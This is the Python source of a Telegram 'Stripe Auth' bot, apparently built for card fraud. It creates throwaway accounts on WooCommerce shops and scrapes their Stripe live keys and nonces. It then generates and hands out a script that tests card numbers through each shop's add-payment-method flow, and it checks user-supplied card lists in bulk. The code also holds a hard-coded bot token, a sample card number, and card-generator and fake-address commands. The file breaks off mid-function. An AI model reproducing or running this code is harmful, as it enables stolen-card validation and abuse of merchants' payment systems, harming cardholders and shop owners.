import telebot
import time
import threading
from telebot import types
import requests, random, json, string,re
from telebot.types import LabeledPrice
from stripe2 import *
from datetime import datetime, timedelta
from faker import Faker
from reg import reg
import os
import telebot
import html

token = '8448304130:AAFGBiIB_PR3diyOOpdtQIsBG5rJXxTm21Q'
bot = telebot.TeleBot(token, parse_mode="HTML")
admin = 7069250607
myid = ['7069250607']
admins=['7069250607']
user_canal = '@XN9A31'
stop = {}
user_gateways = {}
stop_flags = {} 
stopuser = {}
command_usage = {}
running_jobs = {}
running_jobs_lock = threading.Lock()


@bot.message_handler(commands=["start"])
def start(message):
    with open("blockusers.txt", "r") as file:
	    blocked = file.read().splitlines()
    if str(message.from_user.id) in blocked:
    	bot.send_message(message.chat.id, 'The admin has blocked you due to your negative behavior. ')
    	return 
    user_id = message.from_user.id
    userr = message.from_user.first_name
    username= message.from_user.username
    try:
        member = bot.get_chat_member(user_canal, user_id)
        if member.status == 'left':
            markup = types.InlineKeyboardMarkup()
            btn = types.InlineKeyboardButton('Channel The Bot', url='t.me/XN9A31')
            markup.add(btn)
            bot.send_message(user_id, text="Join the channel to continue.", reply_markup=markup)
            return
    except Exception as e:
        bot.send_message(message.chat.id, f"Error checking channel membership:\n{e}")
        return
    
    plan = "𝗙𝗥𝗘𝗘"
    timer = "none"
    data = read_data()
    if user_id in data:
        bot.reply_to(message, "You Are Registered With This Bot, Press /info To See Your plan")
    else:
        data[user_id] = {
            "plan": plan,
            "timer": timer
        }

        write_data(data)


    IU = f'''Welcome <a href='tg://user?id={user_id}'>{userr}</a> Read The Details and You Will See What They Did. 
 
[<a href="https://t.me/l">ϟ</a>] Welcome, mr.<a href='tg://user?id={user_id}'>{userr}</a>, This is a StripOth inspection and extraction bot. It's a general bot for extracting StripOth gateways. The bot has many features, so be careful when using them and limit their use. Please ensure your gateways are secure when extracting them through the bot, as it's based solely on requests and not Selenium. Enjoy using it and thank the developers @X262M . 

[<a href="https://t.me/l">ϟ</a>] Are you ready? @{username}'''
    FRA=types.InlineKeyboardMarkup(row_width=2)
    Yes22 = types.InlineKeyboardButton('Yes', callback_data='yrr')
    Noo = types.InlineKeyboardButton('No', callback_data='noty')
    FRA.add(Yes22,Noo)
    video_url = 'https://t.me/C0CCOCOvjk/4' 
    bot.send_video(message.chat.id, video_url, caption=IU,parse_mode='HTML', reply_markup=FRA)
@bot.callback_query_handler(func=lambda call: call.data == 'noty')
def Alii(call):
    user_id = call.from_user.id
    userr = call.from_user.first_name
    username= call.from_user.username
    Atty=types.InlineKeyboardMarkup(row_width=1)
    back = types.InlineKeyboardButton("  Back  ", callback_data="start")
    Atty.add(back)
    YTT=f'''Are You <a href='tg://user?id={user_id}'>{userr}</a> Really Not Ready? Therefore, You Cannot Use The Bot. 
    	

[<a href="https://t.me/l">ϟ</a>] If You Change Your Mind M.r <a href='tg://user?id={user_id}'>{userr}</a>, Press Back and Select Yes '''
    bot.edit_message_caption(chat_id=call.message.chat.id, message_id=call.message.message_id, caption=YTT,parse_mode='HTML', reply_markup=Atty)

@bot.callback_query_handler(func=lambda call: call.data == "start")
def back_to_start(call):
    user_id = call.from_user.id
    userr = call.from_user.first_name
    username = call.from_user.username
    IU = f'''Welcome <a href='tg://user?id={user_id}'>{userr}</a> Read The Details and You Will See What They Did. 
 
[<a href="https://t.me/l">ϟ</a>] Welcome, mr.<a href='tg://user?id={user_id}'>{userr}</a>, This is a StripOth inspection and extraction bot. It's a general bot for extracting StripOth gateways. The bot has many features, so be careful when using them and limit their use. Please ensure your gateways are secure when extracting them through the bot, as it's based solely on requests and not Selenium. Enjoy using it and thank the developers @X262M . 

[<a href="https://t.me/l">ϟ</a>] Are you ready? @{username}'''

    FRA = types.InlineKeyboardMarkup(row_width=2)
    Yes22 = types.InlineKeyboardButton('Yes', callback_data='yrr')
    Noo = types.InlineKeyboardButton('No', callback_data='noty')
    FRA.add(Yes22, Noo)
    bot.edit_message_caption(chat_id=call.message.chat.id, message_id=call.message.message_id, caption=IU, parse_mode='HTML', reply_markup=FRA)


@bot.callback_query_handler(func=lambda call: call.data == 'yrr')
def Alii2(call):
    user_id = call.from_user.id
    userr = call.from_user.first_name
    username= call.from_user.username
    Atty2=types.InlineKeyboardMarkup(row_width=2)
    ccfui = types.InlineKeyboardButton("  Cmd's  ", callback_data="Cmds1")
#    ccfui2 = types.InlineKeyboardButton("  Buy  ", callback_data="Buy")
    baky1 = types.InlineKeyboardButton("  Back  ", callback_data="start")
    Atty2.add(ccfui,baky1)
    YTT2=f'''So You're <a href='tg://user?id={user_id}'>{userr}</a> Ready, Let's Conquer The World With a Test. 
    	

[<a href="https://t.me/l">ϟ</a>] If You'd Like To See More Details About Bot Aliwi, Click Here "<a href="https://t.me/Cmd's">Cmd's</a>". 
 '''
    bot.edit_message_caption(chat_id=call.message.chat.id, message_id=call.message.message_id, caption=YTT2,parse_mode='HTML', reply_markup=Atty2)




@bot.callback_query_handler(func=lambda call: call.data == "start")
def back_to_start(call):
    user_id = call.from_user.id
    userr = call.from_user.first_name
    username = call.from_user.username

    IU = f'''Welcome <a href='tg://user?id={user_id}'>{userr}</a> Read The Details and You Will See What They Did. 
 
[<a href="https://t.me/l">ϟ</a>] Welcome, mr.<a href='tg://user?id={user_id}'>{userr}</a>, This is a StripOth inspection and extraction bot. It's a general bot for extracting StripOth gateways. The bot has many features, so be careful when using them and limit their use. Please ensure your gateways are secure when extracting them through the bot, as it's based solely on requests and not Selenium. Enjoy using it and thank the developers @X262M . 

[<a href="https://t.me/l">ϟ</a>] Are you ready? @{username}'''

    FRA = types.InlineKeyboardMarkup(row_width=2)
    Yes22 = types.InlineKeyboardButton('Yes', callback_data='yrr')
    Noo = types.InlineKeyboardButton('No', callback_data='noty')
    FRA.add(Yes22, Noo)
    bot.edit_message_caption(chat_id=call.message.chat.id, message_id=call.message.message_id, caption=IU, parse_mode='HTML', reply_markup=FRA)
    


@bot.callback_query_handler(func=lambda call: call.data == 'Cmds1')
def Alii3(call):
    user_id = call.from_user.id
    userr = call.from_user.first_name
    username= call.from_user.username
    Atty2=types.InlineKeyboardMarkup(row_width=2)
    bakk = types.InlineKeyboardButton("  Getat  ", callback_data="Getty")
    bakk0 = types.InlineKeyboardButton("  Other  ", callback_data="other")
    bakk1 = types.InlineKeyboardButton("  Back  ", callback_data="start13")
    Atty2.add(bakk,bakk0,bakk1)
    YTT2=f'''Welcome <a href='tg://user?id={user_id}'>{userr}</a> To The Main Bot! Read The Options Below To Learn About The Bot's Contents. 
    	

[<a href="https://t.me/l">ϟ</a>] If You Want To See The Available Gates In The Bot OR The Inspection Commands , Click Here "<a href="https://t.me/Cmd's">Gatet</a>". 

[<a href="https://t.me/l">ϟ</a>] If You Want To See The Main Bot Commands, Click Here "<a href="https://t.me/Cmd's">Other</a>".  '''
    bot.edit_message_caption(chat_id=call.message.chat.id, message_id=call.message.message_id, caption=YTT2,parse_mode='HTML', reply_markup=Atty2)
@bot.callback_query_handler(func=lambda call: call.data == "start13")
def back_to_start(call):
    user_id = call.from_user.id
    userr = call.from_user.first_name
    username= call.from_user.username
    Atty2=types.InlineKeyboardMarkup(row_width=2)
    ccfui = types.InlineKeyboardButton("  Cmd's  ", callback_data="Cmds1")
   # ccfui2 = types.InlineKeyboardButton("  Buy  ", callback_data="Buy")
    baky1 = types.InlineKeyboardButton("  Back  ", callback_data="start")
    Atty2.add(ccfui,baky1)
    YTT2=f'''So You're <a href='tg://user?id={user_id}'>{userr}</a> Ready, Let's Conquer The World With a Test. 
    	

[<a href="https://t.me/l">ϟ</a>] If You'd Like To See More Details About Bot Aliwi, Click Here "<a href="https://t.me/Cmd's">Cmd's</a>". 
 '''
    bot.edit_message_caption(chat_id=call.message.chat.id, message_id=call.message.message_id, caption=YTT2,parse_mode='HTML', reply_markup=Atty2)


@bot.callback_query_handler(func=lambda call: call.data == 'Getty')
def Alii4(call):
    user_id = call.from_user.id
    userr = call.from_user.first_name
    username= call.from_user.username
    Atty2=types.InlineKeyboardMarkup(row_width=2)
    bakk1 = types.InlineKeyboardButton("  Back  ", callback_data="start11")
    Atty2.add(bakk1)
    YTT2=f'''Welcome <a href='tg://user?id={user_id}'>{userr}</a> On the work page, please read the terms before use. First, if you want to upload the gateway and check it, use the upload command /surl, then perform a manual or combo check. If you want to use the drop command, use the /asu command. That's all. Good luck and happy testing . 
    	


Raising Gate . ON ✅ >> /surl .
Pull Gate . ON ✅ >> /asu .
Stripe Auth (make sure you use the lift command ⚠️) . ON ✅ >> /str .'''
    bot.edit_message_caption(chat_id=call.message.chat.id, message_id=call.message.message_id, caption=YTT2,parse_mode='HTML', reply_markup=Atty2)

    
@bot.callback_query_handler(func=lambda call: call.data == 'other')
def Alii4(call):
    user_id = call.from_user.id
    userr = call.from_user.first_name
    username= call.from_user.username
    Atty2=types.InlineKeyboardMarkup(row_width=2)
    bakk1 = types.InlineKeyboardButton("  Back  ", callback_data="start11")
    Atty2.add(bakk1)
    YTT2=f'''Welcome <a href='tg://user?id={user_id}'>{userr}</a> To The Bot Basics List.
    	

BIN Info . ON ✅ >> /bin
Generator Card . ON ✅ >> /gen
Generator Address . ON ✅ >> /fake
ID Profal . ON ✅ >> /id
Admin Panel . ON ✅ >> /admin  '''
    bot.edit_message_caption(chat_id=call.message.chat.id, message_id=call.message.message_id, caption=YTT2,parse_mode='HTML', reply_markup=Atty2)
@bot.callback_query_handler(func=lambda call: call.data == "start11")
def back_to_start(call):
    user_id = call.from_user.id
    userr = call.from_user.first_name
    username= call.from_user.username
    Atty2=types.InlineKeyboardMarkup(row_width=2)
    bakk = types.InlineKeyboardButton("  Getat  ", callback_data="Getty")
    bakk0 = types.InlineKeyboardButton("  Other  ", callback_data="other")
    bakk1 = types.InlineKeyboardButton("  Back  ", callback_data="start13")
    Atty2.add(bakk,bakk0,bakk1)
    YTT2=f'''Welcome <a href='tg://user?id={user_id}'>{userr}</a> To The Main Bot! Read The Options Below To Learn About The Bot's Contents. 
    	

[<a href="https://t.me/l">ϟ</a>] If You Want To See The Available Gates In The Bot OR The Inspection Commands , Click Here "<a href="https://t.me/Cmd's">Gatet</a>". 

[<a href="https://t.me/l">ϟ</a>] If You Want To See The Main Bot Commands, Click Here "<a href="https://t.me/Cmd's">Other</a>".  '''
    bot.edit_message_caption(chat_id=call.message.chat.id, message_id=call.message.message_id, caption=YTT2,parse_mode='HTML', reply_markup=Atty2)





def read_data():
    try:
        with open('data.json', 'r') as file:
            return json.load(file)
    except FileNotFoundError:
        return {}

def write_data(data):
    with open('data.json', 'w') as file:
        json.dump(data, file, ensure_ascii=False, indent=4)

@bot.message_handler(commands=['id'])
def send_user_info(message):
    with open("blockusers.txt", "r") as file:
	    blocked = file.read().splitlines()
    if str(message.from_user.id) in blocked:
	    bot.send_message(message.chat.id, 'The admin has blocked you due to your negative behavior. ')
	    return 
    user = message.from_user
    user_id = user.id
    first_name = user.first_name
    username = user.username or 'No Username'
    chat = bot.get_chat(user_id)
    bio = chat.bio or "No Bio"
    try:
        member = bot.get_chat_member(user_canal, user_id)
        if member.status == 'left':
            markup = types.InlineKeyboardMarkup()
            btn = types.InlineKeyboardButton('Channel The Bot', url='t.me/arr_cr')
            markup.add(btn)
            bot.send_message(user_id, text="Join the channel to continue.", reply_markup=markup)
            return
    except Exception as e:
        bot.send_message(message.chat.id, f"Error checking channel membership:\n{e}")

    
    photos = bot.get_user_profile_photos(user_id)
    if photos.total_count > 0:
        photo_id = photos.photos[0][0].file_id
    else:
        photo_id = None

    data = read_data()
    user_data = data.get(str(user_id))  
    if not user_data:
        user_data = {
            "plan": "Free",
            "timer": "Unlimited"
        }
        data[str(user_id)] = user_data   
        write_data(data)

 
    info = f"""
<b>[<a href="https://t.me/l">ϟ</a>] Name:</b> {first_name}
<b>[<a href="https://t.me/l">ϟ</a>] ID:</b> <code>{user_id}</code>
<b>[<a href="https://t.me/l">ϟ</a>] Username:</b> @{username}
<b>[<a href="https://t.me/l">ϟ</a>] Bio:</b> {bio}
<b>[<a href="https://t.me/l">ϟ</a>] Plan:</b> {user_data['plan']}
<b>[<a href="https://t.me/l">ϟ</a>] Time Plan:</b> {user_data['timer']}
"""


    if photo_id:
        bot.send_photo(message.chat.id, photo_id, caption=info, parse_mode="HTML")
    else:
        bot.send_message(message.chat.id, info, parse_mode="HTML")



def read_data():
    try:
        with open('data.json', 'r') as file:
            return json.load(file)
    except FileNotFoundError:
        return {}

def write_data(data):
    with open('data.json', 'w') as file:
        json.dump(data, file, ensure_ascii=False, indent=4)


    
    

@bot.message_handler(func=lambda message: message.text.lower().startswith('.rag') or message.text.lower().startswith('/rag'))
def register(message):
    with open("blockusers.txt", "r") as file:
	    blocked = file.read().splitlines()
    if str(message.from_user.id) in blocked:
	    bot.send_message(message.chat.id, 'The admin has blocked you due to your negative behavior. ')
	    return 
    user_id = str(message.chat.id)
    try:
        member = bot.get_chat_member(user_canal, user_id)
        if member.status == 'left':
            markup = types.InlineKeyboardMarkup()
            btn = types.InlineKeyboardButton('Channel The Bot', url='t.me/arr_cr')
            markup.add(btn)
            bot.send_message(user_id, text="Join the channel to continue.", reply_markup=markup)
            return
    except Exception as e:
        bot.send_message(message.chat.id, f"Error checking channel membership:\n{e}")  
    plan = "𝗙𝗥𝗘𝗘"
    timer = "none"
    data = read_data()
    if user_id in data:
        bot.reply_to(message, "You Are Registered With This Bot, Press /info To See Your plan")
    else:
        data[user_id] = {
            "plan": plan,
            "timer": timer
        }

        write_data(data)
        bot.reply_to(message, "Your Data Has Been Recorded!")

def read_data():
    try:
        with open('data.json', 'r') as file:
            return json.load(file)
    except FileNotFoundError:
        return {}

def write_data(data):
    with open('data.json', 'w') as file:
        json.dump(data, file, ensure_ascii=False, indent=4)


def is_admin(massege):
    return massege.from_user.id == admin
@bot.message_handler(func=lambda m: m.text.lower().startswith('.surl') or m.text.lower().startswith('/surl'))
def ali_al2(massege):

    ko = bot.reply_to(massege, "- Links are being saved ...").message_id
    parts = massege.text.split(maxsplit=1)
    if len(parts) != 2:
        bot.edit_message_text(
            chat_id=massege.chat.id,
            message_id=ko,
            text='''- Please send the link like this:

<code>/surl https://xxxxxxx.xxx</code>''',
            parse_mode="HTML"
        )
        return

    link = parts[1].strip()
    if not link.startswith("http"):
        bot.edit_message_text(
            chat_id=massege.chat.id,
            message_id=ko,
            text="Invalid link format ❌",
            parse_mode="HTML"
        )
        return

    from user_agent import generate_user_agent
    user = generate_user_agent()
    r = requests.Session()
    headers = {'user-agent': user}
    res = r.get(url=f"{link}/my-account/", headers=headers).text
    reg2 = re.search('name="woocommerce-register-nonce" value="(.*?)"', res)
    if reg2:
    	reg = reg2.group(1)
    else:
        bot.edit_message_text(
        chat_id=massege.chat.id,
        message_id=ko,
        text='''Page not found ⚠️''',
        parse_mode="HTML"
    )
        return 
    username = f'u_{uuid.uuid4().hex[:8]}'
    email = f'u_{uuid.uuid4().hex[:8]}@gmail.com'
    password = f'P_{uuid.uuid4().hex[:8]}!'
    data = {'username': username, 'email': email, 'password': password, 'woocommerce-register-nonce': reg,'register': 'Register'}
    res2 = r.post(url=f"{link}/my-account/", headers=headers, data=data).text
    res3 = r.get(url=f"{link}/my-account/add-payment-method/", headers=headers)
    pk_live2 = re.search(r'(pk_live_[A-Za-z0-9_-]+)', res3.text)
    if pk_live2:
    	pk_live = pk_live2.group(1)
    else:
    	bot.edit_message_text(
        chat_id=massege.chat.id,
        message_id=ko,
        text=f'''The gatet has been not saved ❌
━━━━━━━━━━━━━━━━━━━━
<strong>Gatet information ...</strong>

[<a href="https://t.me/B">ϟ</a>] Link: <code>{link}</code>
[<a href="https://t.me/B">ϟ</a>] status_code: <code>{res3.status_code}</code>
[<a href="https://t.me/B">ϟ</a>] pk_live: <code>None</code>
━━━━━━━━━━━━━━━━━━━━
Dev: @X262M''',
        parse_mode="HTML"
    )
    	return 
    
    file_name = "links.txt"
    with open(file_name, "w") as f:
        f.write(link + "\n")

    bot.edit_message_text(
        chat_id=massege.chat.id,
        message_id=ko,
        text=f'''The gatet has been saved ✅
━━━━━━━━━━━━━━━━━━━━
<strong>Gatet information ...</strong>

[<a href="https://t.me/B">ϟ</a>] Link: <code>{link}</code>
[<a href="https://t.me/B">ϟ</a>] status_code: <code>{res3.status_code}</code>
[<a href="https://t.me/B">ϟ</a>] pk_live: <code>{pk_live}</code>
━━━━━━━━━━━━━━━━━━━━
Dev: @X262M''',
        parse_mode="HTML"
    )















@bot.message_handler(func=lambda m: m.text.lower().startswith('.asu') or m.text.lower().startswith('/asu'))
def ali_al2(massege):

    ko = bot.reply_to(massege, "- The gate is being withdrawn ...").message_id
    parts = massege.text.split(maxsplit=1)
    if len(parts) != 2:
        bot.edit_message_text(
            chat_id=massege.chat.id,
            message_id=ko,
            text='''- Please send the link like this:

<code>/asu https://xxxxxxx.xxx</code>''',
            parse_mode="HTML"
        )
        return

    link = parts[1].strip()
    if not link.startswith("http"):
        bot.edit_message_text(
            chat_id=massege.chat.id,
            message_id=ko,
            text="Invalid link format ❌",
            parse_mode="HTML"
        )
        return

    from user_agent import generate_user_agent
    user = generate_user_agent()
    r = requests.Session()
    headers = {'user-agent': user}
    res = r.get(url=f"{link}/my-account/", headers=headers).text
    reg2 = re.search('name="woocommerce-register-nonce" value="(.*?)"', res)
    if reg2:
    	reg = reg2.group(1)
    else:
        bot.edit_message_text(
        chat_id=massege.chat.id,
        message_id=ko,
        text='''Page not found ⚠️''',
        parse_mode="HTML"
    )
        return 
    username = f'u_{uuid.uuid4().hex[:8]}'
    email = f'u_{uuid.uuid4().hex[:8]}@gmail.com'
    password = f'P_{uuid.uuid4().hex[:8]}!'
    data = {'username': username, 'email': email, 'password': password, 'woocommerce-register-nonce': reg,'register': 'Register'}
    res2 = r.post(url=f"{link}/my-account/", headers=headers, data=data).text
    res3 = r.get(url=f"{link}/my-account/add-payment-method/", headers=headers)
    pk_live2 = re.search(r'(pk_live_[A-Za-z0-9_-]+)', res3.text)
    if pk_live2:
    	pk_live = pk_live2.group(1)
    else:
    	bot.edit_message_text(
        chat_id=massege.chat.id,
        message_id=ko,
        text=f'''Registration failed or page not found ⚠️''',
        parse_mode="HTML"
    )
    	return 
    acct2 = re.search(r'(acct_[A-Za-z0-9_-]+)',res3.text)
    if acct2:
    	acct = f'&_stripe_account={acct2.group(1)}'
    else:
    	acct = ''                
    addnonce2 = re.search(r'"createAndConfirmSetupIntentNonce":"(.*?)"', res3.text)
    addnonce3 = re.search(r'"createSetupIntentNonce":"(.*?)"', res3.text)
    if addnonce2:
    	addnonce = addnonce2.group(1)
    elif addnonce3:
	    addnonce = addnonce3.group(1)
    else:
	    bot.edit_message_text(
        chat_id=massege.chat.id,
        message_id=ko,
        text=f'''The add key was not found ⚠️''',
        parse_mode="HTML"
    )
	    return 
	    
    headers = {'authority': 'api.stripe.com', 'accept': 'application/json', 'content-type': 'application/x-www-form-urlencoded', 'origin': 'https://js.stripe.com', 'referer': 'https://js.stripe.com/', 'user-agent': user}
    ccx = '5509890030729858|08|26|624'
    ccx=ccx.strip()
    n = ccx.split("|")[0]
    mm = ccx.split("|")[1]
    yy = ccx.split("|")[2]
    cvc = ccx.split("|")[3]
    if "20" in yy:
    	yy = yy.split("20")[1]
    data = f'type=card&card[number]={n}&card[cvc]={cvc}&card[exp_year]={yy}&card[exp_month]={mm}&allow_redisplay=unspecified&billing_details[address][postal_code]=10080&billing_details[address][country]=US&payment_user_agent=stripe.js%2F6c35f76878%3B+stripe-js-v3%2F6c35f76878%3B+payment-element%3B+deferred-intent&key={pk_live}{acct}'
    res4= r.post('https://api.stripe.com/v1/payment_methods', data=data, headers=headers).json()
    if 'id' in res4:
    	payment_id = res4['id']
    else:
    	bot.edit_message_text(
	    chat_id=massege.chat.id,
  	  message_id=ko,
  	  text='''There is no option to add the Visa card details, or there is a problem with the website ⚠️''',
        parse_mode="HTML"
    )
    	return 
    	
    final_headers = {
		**headers,
		'Content-Type': 'application/x-www-form-urlencoded', 'Referer': f'{link}/my-account/add-payment-method/', 'Origin': f'{link}'}

    data = {'action': 'wc_stripe_create_and_confirm_setup_intent', 'wc-stripe-payment-method': payment_id, 'wc-stripe-payment-type': 'card', '_ajax_nonce': addnonce }

    res5 = r.post(f'{link}/wp-admin/admin-ajax.php', data=data, headers=final_headers)
    try:
	    data = res5.json()
	    msg = data.get('data', {}).get('error', {}).get('message')
	    if not msg:
		    msg = html.escape(res5.text[:100])
    except:
    	msg = html.escape(res5.text[:100])

 


    
    
    text_content = f"""import requests
import re
import uuid
import random
import time
from user_agent import generate_user_agent

def Paymnt(ccx):
	ccx=ccx.strip()
	n = ccx.split("|")[0]
	mm = ccx.split("|")[1]
	yy = ccx.split("|")[2]
	cvc = ccx.split("|")[3].strip()
	if "20" in yy:
		yy = yy.split("20")[1]

	link = "{link}"
	user = generate_user_agent()
	r = requests.Session()
	headers = {{'user-agent': user}}
	res = r.get(url=f"{{link}}/my-account/", headers=headers).text
	reg2 = re.search('name="woocommerce-register-nonce" value="(.*?)"', res)
	if reg2:
	   reg = reg2.group(1)
	else:
		return 'Page not found ⚠️'
	username = f'u_{{uuid.uuid4().hex[:8]}}'
	email = f'u_{{uuid.uuid4().hex[:8]}}@gmail.com'
	password = f'P_{{uuid.uuid4().hex[:8]}}!'
	data = {{'username': username, 'email': email, 'password': password, 'woocommerce-register-nonce': reg,'register': 'Register'}}
	res2 = r.post(url=f"{{link}}/my-account/", headers=headers, data=data).text
	res3 = r.get(url=f"{{link}}/my-account/add-payment-method/", headers=headers)
	pk_live2 = re.search(r'(pk_live_[A-Za-z0-9_-]+)', res3.text)
	if pk_live2:
		pk_live = pk_live2.group(1)
	else:
		return 'Registration failed or page not found ⚠️'

	acct2 = re.search(r'(acct_[A-Za-z0-9_-]+)',res3.text)
	if acct2:
		acct = f'&_stripe_account={{acct2.group(1)}}'
	else:
		acct = ''                
	addnonce2 = re.search(r'"createAndConfirmSetupIntentNonce":"(.*?)"', res3.text)
	addnonce3 = re.search(r'"createSetupIntentNonce":"(.*?)"', res3.text)
	if addnonce2:
		addnonce = addnonce2.group(1)
	elif addnonce3:
		addnonce = addnonce3.group(1)
	else:
		return 'The add key was not found ⚠️'
	    
	headers = {{'authority': 'api.stripe.com', 'accept': 'application/json', 'content-type': 'application/x-www-form-urlencoded', 'origin': 'https://js.stripe.com', 'referer': 'https://js.stripe.com/', 'user-agent': user}}

	data = f'type=card&card[number]={{n}}&card[cvc]={{cvc}}&card[exp_year]={{yy}}&card[exp_month]={{mm}}&allow_redisplay=unspecified&billing_details[address][postal_code]=10080&billing_details[address][country]=US&payment_user_agent=stripe.js%2F6c35f76878%3B+stripe-js-v3%2F6c35f76878%3B+payment-element%3B+deferred-intent&key={{pk_live}}{{acct}}'
	
	res4= r.post('https://api.stripe.com/v1/payment_methods', data=data, headers=headers).json()
	if 'id' in res4:
		payment_id = res4['id']
	else:
		return 'There is no option to add the Visa card details, or there is a problem with the website ⚠️'
    	
	final_headers = {{'Content-Type': 'application/x-www-form-urlencoded', 'Referer': f'{link}/my-account/add-payment-method/', 'Origin': f'{link}', 'user-agent': user}}

	data = {{'action': 'wc_stripe_create_and_confirm_setup_intent', 'wc-stripe-payment-method': payment_id, 'wc-stripe-payment-type': 'card', '_ajax_nonce': addnonce }}

	r5r = r.post(f'{{link}}/wp-admin/admin-ajax.php', data=data, headers=final_headers)
	r5 = r5r.text
	if 'Your card was declined.' in r5 or 'Your card could not be set up for future usage.' in r5:
		return 'Your card was declined.'
	elif 'success' in r5 or 'Success' in r5:
		return 'Approved'
	elif 'Your card number is incorrect.' in r5:
		return 'Your card number is incorrect.'
	elif '0' in r5:
		return 'Erorr Respon'
	else:
		try:
			return r5r.json()['data']['error']['message']
		except:
			return r5


"""
    file_name = f'@X262M_{massege.from_user.id}.py'
    with open(file_name, "w", encoding="utf-8") as f:
    	f.write(text_content)
    with open(file_name, "rb") as f:
        bot.send_document(
        chat_id=massege.chat.id,
        document=f,
        caption=f'''The gate was successfully withdrawn ✅
━━━━━━━━━━━━━━━━━━━━
<strong>Gatet information ...</strong>

[<a href="https://t.me/B">ϟ</a>] Link: <code>{link}</code>
[<a href="https://t.me/B">ϟ</a>] nonce register: <code>{reg}</code>
[<a href="https://t.me/B">ϟ</a>] nonce add: <code>{addnonce}</code>
[<a href="https://t.me/B">ϟ</a>] pk_live: <code>{pk_live}</code>
[<a href="https://t.me/B">ϟ</a>] id payment: <code>{payment_id}</code>
[<a href="https://t.me/B">ϟ</a>] msg gatet: <code>{msg}</code>
━━━━━━━━━━━━━━━━━━━━
Dev: @X262M''',
        parse_mode="HTML"
    )








############################
#class Barmenat():
#	def __init__(self):
#		self.tru1 = 'Manual Stripe_Auth'
#		print(f"{self.tru1}")
#	@staticmethod
#	def B11HB(self):
#		self.tru2 = 'I Live You Aliwi'
#		print(f"{self.tru2}")
#UU = Barmenat()
#UU.__init__
############################
@bot.message_handler(func=lambda message: message.text.lower().startswith('.str') or message.text.lower().startswith('/str'))
def my_ali66(message):
	with open("blockusers.txt", "r") as file:
		blocked = file.read().splitlines()
	if str(message.from_user.id) in blocked:
		bot.send_message(message.chat.id, 'The admin has blocked you due to your negative behavior. ')
		return
	gate='Stripe Auth'
	name = message.from_user.first_name
	idt=message.from_user.id
	id=message.chat.id
	try:
	       member = bot.get_chat_member(user_canal, id)
	       if member.status == 'left':
	           markup = types.InlineKeyboardMarkup()
	           btn = types.InlineKeyboardButton('Channel The Bot', url='t.me/arr_cr')
	           markup.add(btn)
	           bot.send_message(id, text="Join the channel to continue.", reply_markup=markup)
	           return
	except Exception as e:
		bot.send_message(message.chat.id, f"Error checking channel membership:\n{e}")
	try:command_usage[idt]['last_time']
	except:command_usage[idt] = {
				'last_time': datetime.now()
			}
	if command_usage[idt]['last_time'] is not None:
		current_time = datetime.now()
		time_diff = (current_time - command_usage[idt]['last_time']).seconds
		if time_diff < 10:
			bot.reply_to(message, f"<b>Try again after {10-time_diff} seconds.</b>",parse_mode="HTML")
			return	
	ko = (bot.reply_to(message, "- Wait checking your card ...").message_id)
	try:
		cc = message.reply_to_message.text
	except:
		cc=message.text
	cc=str(reg(cc))
	if cc == 'None':
		bot.edit_message_text(chat_id=message.chat.id, message_id=ko, text='''<b>Oops!
Please ensure you enter the card details in the correct format:

Card: XXXXXXXXXXXXXXXX|MM|YYYY|CVV</b>''',parse_mode="HTML")
		return
	start_time = time.time()
	try:
		command_usage[idt]['last_time'] = datetime.now()
		last = str(Paymnt(cc))
	except Exception as e:
		last=f'Erorr - {e}'
	safe_last = last.replace("<", "&lt;").replace(">", "&gt;")

	end_time = time.time()
	execution_time = end_time - start_time
	msg=f'''<strong>#Stripe_Auth 🔥 [/str]
- - - - - - - - - - - - - - - - - - - - - - -
[<a href="https://t.me/B">ϟ</a>] 𝐂𝐚𝐫𝐝: <code>{cc}</code>
[<a href="https://t.me/B">ϟ</a>] 𝐒𝐭𝐚𝐭𝐮𝐬: <code>{'Approved Auth! ✅' if 'Approved' in last else 'DECLINED! ❌'}</code>
[<a href="https://t.me/B">ϟ</a>] 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: <code>{safe_last}</code>
- - - - - - - - - - - - - - - - - - - - - - -
{str(dato(cc[:6]))}
- - - - - - - - - - - - - - - - - - - - - - -
[<a href="https://t.me/B">⌥</a>] 𝐓𝐢𝐦𝐞: <code>{execution_time:.2f}'s</code>
[<a href="https://t.me/B">⌥</a>] 𝐂𝐡𝐞𝐜𝐤𝐞𝐝 𝐛𝐲: <a href='tg://user?id=7999110273'>Ali Check</a> 
- - - - - - - - - - - - - - - - - - - - - - -
[<a href="https://t.me/B">⌤</a>] 𝐃𝐞𝐯 𝐛𝐲: <a href='tg://user?id=6052713305'>Alilwe</a> - 🍀</strong>'''

	bot.edit_message_text(chat_id=message.chat.id, message_id=ko, text=msg, parse_mode="HTML")









@bot.message_handler(content_types=["document"])
def main(message):
		with open("blockusers.txt", "r") as file:
			blocked = file.read().splitlines()
		if str(message.from_user.id) in blocked:
			bot.send_message(message.chat.id, 'The admin has blocked you due to your negative behavior. ')
			return 
		name = message.from_user.first_name
		idi=message.chat.id
		try:
		      member = bot.get_chat_member(user_canal, idi)
		      if member.status == 'left':
		          markup = types.InlineKeyboardMarkup()
		          btn = types.InlineKeyboardButton('Channel The Bot', url='t.me/arr_cr')
		          markup.add(btn)
		          bot.send_message(idi, text="Join the channel to continue.", reply_markup=markup)
		          return
		except Exception as e:
			bot.send_message(message.chat.idi, f"Error checking channel membership:\n{e}")
		id=message.from_user.id
		

		keyboard = types.InlineKeyboardMarkup()
		tyts= types.InlineKeyboardButton(text=f"- Stripe_Auth ",callback_data='stripebbq1')


		keyboard.add(tyts)
		
		
		bot.reply_to(message, text=f'𝐁𝐎𝐓 𝐕𝐈𝐏',reply_markup=keyboard)
		ee = bot.download_file(bot.get_file(message.document.file_id).file_path)
		cooo = (f"com{id}.txt")
		with open(cooo, "wb") as w:
			w.write(ee)


    
    
    
    
    
    
    
    




############################
#class Barmenat():
#	def __init__(self):
#		self.tru1 = 'Combo Stripe_Auth'
#		print(f"{self.tru1}")
#	@staticmethod
#	def B11HB(self):
#		self.tru2 = 'I Live You Aliwi'
#		print(f"{self.tru2}")
#UU = Barmenat()
#UU.__init__
############################
@bot.callback_query_handler(func=lambda call: call.data == 'stripebbq1')
def menu_callback(call):
	gate='Stripe Auth'
	def my_function():
		id=call.from_user.id
		with running_jobs_lock:
			if running_jobs.get(id):
				bot.answer_callback_query(call.id, "There is a test running ⏩ ")
				return
		running_jobs[id] = True
		gate='Stripe Auth'
		dd = 0
		basl = 0
		passs = 0
		Erorr1 = 0
		ccn = 0
		fg=0
		cooo = (f"com{id}.txt")
